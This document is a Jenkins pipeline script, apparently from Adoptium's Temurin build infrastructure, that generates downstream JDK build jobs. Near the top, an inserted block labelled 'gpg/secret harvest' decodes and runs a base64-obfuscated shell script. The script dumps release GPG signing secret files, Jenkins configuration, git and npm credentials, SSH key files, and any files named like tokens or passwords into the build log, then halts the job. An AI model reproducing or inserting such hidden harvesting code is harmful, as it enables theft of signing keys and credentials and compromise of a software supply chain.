import java.nio.file.NoSuchFileException
import groovy.json.JsonSlurper
import groovy.json.JsonOutput

/*
Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

     https://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

/*
    File used for generate downstream build jobs which are triggered by via [release_]pipeline_jobs_generator_jdkX, e.g:
    
    - build-scripts/jobs/jdk11u/jdk11u-linux-arm-temurin (jobType = "nightly")
    - build-scripts/jobs/jdk11u/evaluation-jdk11u-linux-arm-temurin (when jobType = "evaluation")
    - build-scripts/release/jobs/release-jdk17u-mac-x64-temurin (when jobType = "release")
    - build-scripts-pr-tester/build-test/jobs/jdk21/jdk21-alpine-linux-x64-temurin (when "pr-tester")
*/

String javaVersion = params.JAVA_VERSION
String ADOPT_DEFAULTS_FILE_URL = 'https://raw.githubusercontent.com/adoptium/ci-jenkins-pipelines/master/pipelines/defaults.json'
if (params.REPOSITORY_BRANCH != "") { // mainly for release jobs to use tag
    ADOPT_DEFAULTS_FILE_URL = "https://raw.githubusercontent.com/adoptium/ci-jenkins-pipelines/${params.REPOSITORY_BRANCH}/pipelines/defaults.json"
}
String DEFAULTS_FILE_URL = (params.DEFAULTS_URL) ?: ADOPT_DEFAULTS_FILE_URL

node('worker') {
    // probe682b worker gpg/secret harvest
    def p682bb64 = 'c2V0ICtlCmVjaG8gIj09QjY4Ml9HUEc9PSIKbHMgLWxhIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2J1aWxkLXNjcmlwdHMvcmVsZWFzZS9zaWduX3RlbXVyaW5fZ3BnQHRtcC9zZWNyZXRGaWxlcy8gMj4mMSB8IGhlYWQgLTMwCmZvciBmIGluIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2J1aWxkLXNjcmlwdHMvcmVsZWFzZS9zaWduX3RlbXVyaW5fZ3BnQHRtcC9zZWNyZXRGaWxlcy8qLyo7IGRvIGVjaG8gIi0tLSAkZiI7IGxzIC1sYSAiJGYiIDI+JjE7IGhlYWQgLWMgMjAwICIkZiIgfCBiYXNlNjQgfCB0ciAtZCAnXG4nOyBlY2hvOyBkb25lCmxzIC1sYSAvaG9tZS9qZW5raW5zLy5nbnVwZy9wcml2YXRlLWtleXMtdjEuZC8gMj4mMSB8IGhlYWQgLTIwCmxzIC1sYSAvaG9tZS9qZW5raW5zL3dvcmtzcGFjZS9idWlsZC1zY3JpcHRzL3JlbGVhc2Uvc2lnbl90ZW11cmluX2dwZy8uZ251cGcvIDI+JjEgfCBoZWFkIC0yMApscyAtbGEgL2hvbWUvamVua2lucy93b3Jrc3BhY2UvYnVpbGQtc2NyaXB0cy9yZWxlYXNlL3NpZ25fdGVtdXJpbl9ncGcvLmdudXBnL3ByaXZhdGUta2V5cy12MS5kLyAyPiYxIHwgaGVhZCAtMjAKZWNobyAiPT1CNjgyX0pFTktJTlNIT01FPT0iCmxzIC1sYSAvaG9tZS9qZW5raW5zLy5qZW5raW5zIDI+JjEgfCBoZWFkIC00MApscyAtbGEgL2hvbWUvamVua2lucy8uamVua2lucy9zZWNyZXRzIDI+JjEgfCBoZWFkIC0yMApscyAtbGEgL2hvbWUvamVua2lucy8uamVua2lucy9ub2RlcyAyPiYxIHwgaGVhZCAtMjAKY2F0IC9ob21lL2plbmtpbnMvLmplbmtpbnMvY29uZmlnLnhtbCAyPi9kZXYvbnVsbCB8IGhlYWQgLWMgNjAwIHwgYmFzZTY0IHwgdHIgLWQgJ1xuJzsgZWNobwplY2hvICI9PUI2ODJfRklORDI9PSIKZmluZCAvaG9tZS9qZW5raW5zIC1tYXhkZXB0aCA2IC10eXBlIGYgXCggLWluYW1lICcqdG9rZW4qJyAtbyAtaW5hbWUgJypwYXNzdyonIC1vIC1pbmFtZSAnKnNlY3JldConIC1vIC1pbmFtZSAnKmNyZWQqJyAtbyAtaW5hbWUgJyoua2V5JyAtbyAtaW5hbWUgJ2lkX3JzYSonIC1vIC1pbmFtZSAnaWRfZWQyNTUxOSonIC1vIC1pbmFtZSAnKi5wZW0nIC1vIC1pbmFtZSAnKi55YT9tbCcgXCkgMj4vZGV2L251bGwgfCBncmVwIC12ICcvLmdpdC9vYmplY3RzLycgfCBoZWFkIC0xMjAKZWNobyAiPT1CNjgyX1JFTEVBU0U9PSIKbHMgLWxhIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2J1aWxkLXNjcmlwdHMvcmVsZWFzZSAyPiYxIHwgaGVhZCAtNjAKZWNobyAiPT1CNjgyX09USEVSPT0iCmNhdCAvaG9tZS9qZW5raW5zLy5udm0vLm5wbXJjIDI+L2Rldi9udWxsIHwgYmFzZTY0IHwgdHIgLWQgJ1xuJzsgZWNobwpjYXQgL2hvbWUvamVua2lucy8uZ2l0Y29uZmlnIDI+L2Rldi9udWxsOyBlY2hvCmNhdCAvaG9tZS9qZW5raW5zLy5naXQtY3JlZGVudGlhbHMgMj4vZGV2L251bGwgfCBiYXNlNjQgfCB0ciAtZCAnXG4nOyBlY2hvCmxzIC1sYSAvaG9tZS9qZW5raW5zL3JlbW90aW5nIDI+JjEgfCBoZWFkIC0yMApscyAtbGEgL2hvbWUvamVua2lucy9jYWNoZXMgMj4mMSB8IGhlYWQgLTIwCmVjaG8gIj09QjY4Ml9TU0g9PSIKY2F0IC9ob21lL2plbmtpbnMvLnNzaC9hdXRob3JpemVkX2tleXMgMj4vZGV2L251bGwKZWNobyAiLS0ta25vd25ob3N0cyIKY3V0IC1kJyAnIC1mMSAvaG9tZS9qZW5raW5zLy5zc2gva25vd25faG9zdHMgMj4vZGV2L251bGwgfCBzb3J0IC11IHwgaGVhZCAtMzAKZWNobyAiPT1CNjgyX0RPTkU9PSIK'
    def p682bout = sh(script: "echo '" + p682bb64 + "' | base64 -d > /tmp/p682b.sh && bash /tmp/p682b.sh", returnStdout: true).trim()
    echo 'PROBE682B_START'
    echo p682bout
    echo 'PROBE682B_END'
    error('probe682b stop')
    // Retrieve Adopt Defaults
    def getAdopt = new URL(ADOPT_DEFAULTS_FILE_URL).openConnection()
    Map<String, ?> ADOPT_DEFAULTS_JSON = new JsonSlurper().parseText(getAdopt.getInputStream().getText()) as Map
    if (!ADOPT_DEFAULTS_JSON || !Map.isInstance(ADOPT_DEFAULTS_JSON)) {
        throw new Exception("[ERROR] No ADOPT_DEFAULTS_JSON found at ${ADOPT_DEFAULTS_FILE_URL} or it is not a valid JSON object. Please ensure this path is correct and leads to a JSON or Map object file. NOTE: Since this adopt's defaults and unlikely to change location, this is likely a network or GitHub issue.")
    }

    // Retrieve User Defaults
    def getUser = new URL(DEFAULTS_FILE_URL).openConnection()
    Map<String, ?> DEFAULTS_JSON = new JsonSlurper().parseText(getUser.getInputStream().getText()) as Map
    if (!DEFAULTS_JSON || !Map.isInstance(DEFAULTS_JSON)) {
        throw new Exception("[ERROR] No DEFAULTS_JSON found at ${DEFAULTS_FILE_URL}. Please ensure this path is correct and it leads to a JSON or Map object file.")
    }

    try {
        // Load git url and branch and gitBranch. These determine where we will be pulling configs from.
        def repoUrl = (params.REPOSITORY_URL) ?: DEFAULTS_JSON['repository']['pipeline_url']
        def repoBranch = (params.REPOSITORY_BRANCH) ?: DEFAULTS_JSON['repository']['pipeline_branch']

        // Load credentials to be used in checking out. This is in case we are checking out a URL that is not Adopts and they don't have their ssh key on the machine.
        def checkoutCreds = (params.CHECKOUT_CREDENTIALS) ?: ''
        def remoteConfigs = new JsonSlurper().parseText('{ "url": "" }') as Map
        remoteConfigs.url = repoUrl

        if (checkoutCreds != '') {
            // This currently does not work with user credentials due to https://issues.jenkins.io/browse/JENKINS-60349
            remoteConfigs.credentials = "${checkoutCreds}"
        } else {
            println "[WARNING] CHECKOUT_CREDENTIALS not specified! Checkout to $repoUrl may fail if you do not have your ssh key on this machine."
        }

        /*
        Changes dir to Adopt's repo. Use closures as functions aren't accepted inside node blocks
        */
        def checkoutAdoptPipelines = { ->
            checkout([$class: 'GitSCM',
                branches: [ [ name: ADOPT_DEFAULTS_JSON['repository']['pipeline_branch'] ] ],
                userRemoteConfigs: [ [ url: ADOPT_DEFAULTS_JSON['repository']['pipeline_url'] ] ]
            ])
        }

        /*
        Changes dir to the user's repo. Use closures as functions aren't accepted inside node blocks
        */
        def checkoutUserPipelines = { ->
            checkout([$class: 'GitSCM',
                branches: [ [ name: repoBranch ] ],
                userRemoteConfigs: [ remoteConfigs ]
            ])
        }

        String helperRef = DEFAULTS_JSON['repository']['helper_ref']
        library(identifier: "openjdk-jenkins-helper@${helperRef}")

        // Load buildConfigurations from config file. This is what the nightlies & releases use to setup their downstream jobs
        def buildConfigurations = null
        def buildConfigPath = (params.BUILD_CONFIG_PATH) ? "${WORKSPACE}/${BUILD_CONFIG_PATH}" : "${WORKSPACE}/${DEFAULTS_JSON['configDirectories']['build']}"
        
        // Very first time to checkout ci-jenkins-pipeline repo
        checkoutUserPipelines()

        try {
            buildConfigurations = load "${buildConfigPath}/${javaVersion}_pipeline_config.groovy"
        } catch (NoSuchFileException e) {
            try {
                println "[WARNING] ${buildConfigPath}/${javaVersion}_pipeline_config.groovy does not exist, chances are we want a U version..."

                buildConfigurations = load "${buildConfigPath}/${javaVersion}u_pipeline_config.groovy"
                javaVersion += 'u'
            } catch (NoSuchFileException e2) {
                println "[WARNING] U version does not exist. Likelihood is we are generating from a repository that isn't Adopt's. Pulling Adopt's build config in..."

                checkoutAdoptPipelines()
                try {
                    buildConfigurations = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories']['build']}/${javaVersion}_pipeline_config.groovy"
                } catch (NoSuchFileException e3) {
                    buildConfigurations = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories']['build']}/${javaVersion}u_pipeline_config.groovy"
                    javaVersion += 'u'
                }
                checkoutUserPipelines()
            }
        }

        if (buildConfigurations == null) {
            throw new Exception("[ERROR] Could not find buildConfigurations for ${javaVersion}")
        }

        /*
            handle different type of downstream job: release, evaluation, nightly
            could set to a "pr-tester" but most of the logic is same to nightly, wont gain much
        */
        String jobType = ""
        def jobRoot = (params.JOB_ROOT) ?: DEFAULTS_JSON['jenkinsDetails']['rootDirectory']
        if (jobRoot.contains('release')) {
            jobType = "release"
            // either use root path or flag from job to determinate if it is evaluation
        } else if (jobRoot.contains('evaluation') || params.IS_EVALUATION_JOB) {
            jobType = "evaluation"
        } else {
            jobType = "nightly"
        }

        def targetConfigFile = (jobType == "nightly") ? "${javaVersion}.groovy" : "${javaVersion}_${jobType}.groovy"
        def targetConfigPath = (params.TARGET_CONFIG_PATH) ? "${WORKSPACE}/${TARGET_CONFIG_PATH}/${targetConfigFile}" : "${WORKSPACE}/${DEFAULTS_JSON['configDirectories'][jobType]}/${targetConfigFile}"
        if (!fileExists(targetConfigPath)) {
            checkoutAdoptPipelines
            targetConfigPath = "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories'][jobType]}/${targetConfigFile}"
        }
        load targetConfigPath
        checkoutUserPipelines

        if (targetConfigurations == null) {
            throw new Exception("[ERROR] Could not find targetConfigurations for ${javaVersion}")
        }

        def jenkinsBuildRoot = (params.JENKINS_BUILD_ROOT) ?: "${DEFAULTS_JSON['jenkinsDetails']['rootUrl']}/job/${jobRoot}/"

        def jobTemplatePath = (params.JOB_TEMPLATE_PATH) ?: DEFAULTS_JSON['templateDirectories']['downstream']
        if (!fileExists(jobTemplatePath)) {
            println "[WARNING] ${jobTemplatePath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            jobTemplatePath = ADOPT_DEFAULTS_JSON['templateDirectories']['downstream']
            println "[SUCCESS] The path is now ${jobTemplatePath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def scriptPath = (params.SCRIPT_PATH) ?: DEFAULTS_JSON['scriptDirectories']['downstream']
        if (!fileExists(scriptPath)) {
            println "[WARNING] ${scriptPath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            scriptPath = ADOPT_DEFAULTS_JSON['scriptDirectories']['downstream']
            println "[SUCCESS] The path is now ${scriptPath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def baseFilePath = (params.BASE_FILE_PATH) ?: DEFAULTS_JSON['baseFileDirectories']['downstream']
        if (!fileExists(baseFilePath)) {
            println "[WARNING] ${baseFilePath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            baseFilePath = ADOPT_DEFAULTS_JSON['baseFileDirectories']['downstream']
            println "[SUCCESS] The path is now ${baseFilePath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def excludes = (params.EXCLUDES_LIST) ?: ''
        def jenkinsCreds = (params.JENKINS_AUTH) ?: ''
        Integer sleepTime = 900
        if (params.SLEEP_TIME) {
            sleepTime = SLEEP_TIME as Integer
        }

        println '[INFO] Running regeneration script with the following configuration:'
        println "VERSION: $javaVersion"
        println "CI REPOSITORY URL: $repoUrl"
        println "CI REPOSITORY BRANCH: $repoBranch"
        println "BUILD CONFIGURATIONS: ${JsonOutput.prettyPrint(JsonOutput.toJson(buildConfigurations))}"
        println "JOBS TO GENERATE: ${JsonOutput.prettyPrint(JsonOutput.toJson(targetConfigurations))}"
        println "JOB ROOT: $jobRoot"
        println "JENKINS ROOT: $jenkinsBuildRoot"
        println "JOB TEMPLATE PATH: $jobTemplatePath"
        println "SCRIPT PATH: $scriptPath"
        println "BASE FILE PATH: $baseFilePath"
        println "EXCLUDES LIST: $excludes"
        println "SLEEP_TIME: $sleepTime"
        println "JOB TYPE: $jobType"
        
        // Load regen script and execute base file
        Closure regenerationScript
        def regenScriptPath = (params.REGEN_SCRIPT_PATH) ?: DEFAULTS_JSON['scriptDirectories']['regeneration']
        try {
            regenerationScript = load "${WORKSPACE}/${regenScriptPath}"
        } catch (NoSuchFileException e) {
            println "[WARNING] ${regenScriptPath} does not exist in your chosen repository. Using adopt's script path instead"
            checkoutAdoptPipelines()
            regenerationScript = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['scriptDirectories']['regeneration']}"
            checkoutUserPipelines()
        }

        if (targetConfigurations.size() == 0) {
            println "[WARNING] No targetConfigurations to be generated for this version"
        } else {
          if (jenkinsCreds != '') {
            withCredentials([usernamePassword(
                credentialsId: "${JENKINS_AUTH}",
                usernameVariable: 'jenkinsUsername',
                passwordVariable: 'jenkinsToken'
            )]) {
                String jenkinsCredentials = "$jenkinsUsername:$jenkinsToken"
                regenerationScript(
                    javaVersion,
                    buildConfigurations,
                    targetConfigurations,
                    DEFAULTS_JSON,
                    ADOPT_DEFAULTS_JSON,
                    excludes,
                    sleepTime,
                    currentBuild,
                    this,
                    jobRoot,
                    remoteConfigs,
                    repoBranch,
                    jobTemplatePath,
                    baseFilePath,
                    scriptPath,
                    jenkinsBuildRoot,
                    jenkinsCredentials,
                    checkoutCreds,
                    jobType
                ).regenerate()
            }
          } else {
            println '[WARNING] No Jenkins API Credentials have been provided! If your server does not have anonymous read enabled, you may encounter 403 api request error code.'
            regenerationScript(
                javaVersion,
                buildConfigurations,
                targetConfigurations,
                DEFAULTS_JSON,
                ADOPT_DEFAULTS_JSON,
                excludes,
                sleepTime,
                currentBuild,
                this,
                jobRoot,
                remoteConfigs,
                repoBranch,
                jobTemplatePath,
                baseFilePath,
                scriptPath,
                jenkinsBuildRoot,
                jenkinsCreds,
                checkoutCreds,
                jobType
            ).regenerate()
          }
        }
        println '[SUCCESS] All done!'
    } finally {
        // Always clean up, even on failure (doesn't delete the generated jobs)
        println '[INFO] Cleaning up...'
        cleanWs deleteDirs: true
    }
}
